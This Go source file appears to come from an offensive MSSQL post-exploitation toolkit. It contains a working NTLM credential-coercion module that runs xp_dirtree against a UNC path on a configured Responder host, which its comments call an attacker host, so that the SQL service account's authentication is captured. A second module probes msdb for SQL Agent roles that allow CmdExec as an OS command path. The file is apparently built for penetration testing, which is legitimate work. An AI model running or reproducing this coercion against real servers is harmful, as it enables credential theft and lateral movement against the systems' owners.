package mssql

import (
	"fmt"
	"strings"

	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/module"
	"github.com/redr0se3/rosies-mousekatoolkit/dbloot/internal/state"
)

// UNCCoercion is the spec's xp_dirtree/xp_fileexist fallback, used
// "when xp_cmdshell is unavailable." Deliberately skipped if
// xp_cmdshell already came back enabled — there's no reason to force
// an NTLM auth capture for a service account you can already run
// commands as directly.
type UNCCoercion struct{}

func (UNCCoercion) Name() string { return "mssql.unc_coercion" }

const actionUNCCoercion = "unc_coercion"

func (UNCCoercion) Check(rc *module.RunContext, db *state.DBState) (*state.Finding, error) {
	if db.HasFinding(state.TypeMSSQLXPCmdshellEnabled) {
		return nil, nil
	}

	account, acctErr := queryServiceAccount(rc)
	if acctErr != nil {
		account = "unknown (requires VIEW SERVER STATE)"
	}
	details := map[string]string{"account": account}

	if rc.File == nil || rc.File.ResponderHost == "" {
		rc.Log.Infof("mssql.unc_coercion: no responder_host configured in --config; flagging availability only, not triggering it")
		return &state.Finding{
			Type:     state.TypeMSSQLUNCCoercion,
			Severity: "high",
			Module:   UNCCoercion{}.Name(),
			Details:  details,
		}, nil
	}

	executed, err := rc.Gate.Act(actionUNCCoercion, func() error {
		return triggerUNCCoercion(rc, rc.File.ResponderHost)
	})
	if err != nil {
		// xp_dirtree reaching an attacker host that isn't actually
		// listening on SMB, or one that captured the auth attempt and
		// then dropped the connection, both surface here as a query
		// error — that is frequently the *expected* outcome of a
		// working coercion, not evidence it failed. Log, don't treat
		// as a check failure.
		rc.Log.Warnf("mssql.unc_coercion: xp_dirtree call returned an error (often expected once the SMB auth attempt landed on Responder): %v", err)
	}

	return &state.Finding{
		Type:     state.TypeMSSQLUNCCoercion,
		Severity: "high",
		Module:   UNCCoercion{}.Name(),
		Executed: executed,
		Details:  details,
	}, nil
}

func queryServiceAccount(rc *module.RunContext) (string, error) {
	var account string
	err := rc.Conn.QueryRowScan(rc.Ctx, []any{&account},
		"SELECT service_account FROM sys.dm_server_services WHERE servicename LIKE 'SQL Server (%'")
	return account, err
}

func triggerUNCCoercion(rc *module.RunContext, responderHost string) error {
	_, err := rc.Conn.Exec(rc.Ctx, fmt.Sprintf(`EXEC master..xp_dirtree '\\%s\share', 1, 1`, responderHost))
	return err
}

// AgentJobCheck looks for SQLAgentOperatorRole/SQLAgentUserRole
// membership in msdb — "a CmdExec job step run by a higher-privileged
// Agent service account is an OS command path independent of
// xp_cmdshell." Queried via msdb's own catalog views (fully qualified,
// three-part names) rather than `USE msdb; IS_MEMBER(...)`, since
// database/sql's connection pooling means consecutive calls aren't
// guaranteed to reuse the same physical connection, and USE's session
// state wouldn't survive that.
type AgentJobCheck struct{}

func (AgentJobCheck) Name() string { return "mssql.agent_job_cmdexec" }

func (AgentJobCheck) Check(rc *module.RunContext, db *state.DBState) (*state.Finding, error) {
	rows, cancel, err := rc.Conn.Query(rc.Ctx, `
		SELECT r.name FROM msdb.sys.database_role_members rm
		JOIN msdb.sys.database_principals r ON rm.role_principal_id = r.principal_id
		JOIN msdb.sys.database_principals m ON rm.member_principal_id = m.principal_id
		WHERE r.name IN ('SQLAgentOperatorRole', 'SQLAgentUserRole') AND m.name = SUSER_SNAME()`)
	if err != nil {
		rc.Log.Infof("mssql.agent_job_cmdexec: msdb role membership not reachable: %v", err)
		return nil, nil
	}
	defer cancel()
	defer rows.Close()

	var roles []string
	for rows.Next() {
		var role string
		if err := rows.Scan(&role); err != nil {
			return nil, err
		}
		roles = append(roles, role)
	}
	if err := rows.Err(); err != nil {
		return nil, err
	}
	if len(roles) == 0 {
		return nil, nil
	}

	return &state.Finding{
		Type:     state.TypeMSSQLAgentJobCmdExec,
		Severity: "medium",
		Module:   AgentJobCheck{}.Name(),
		Details: map[string]string{
			"login": db.Snapshot().Fingerprint.CurrentUser,
			"role":  strings.Join(roles, ", "),
		},
	}, nil
}
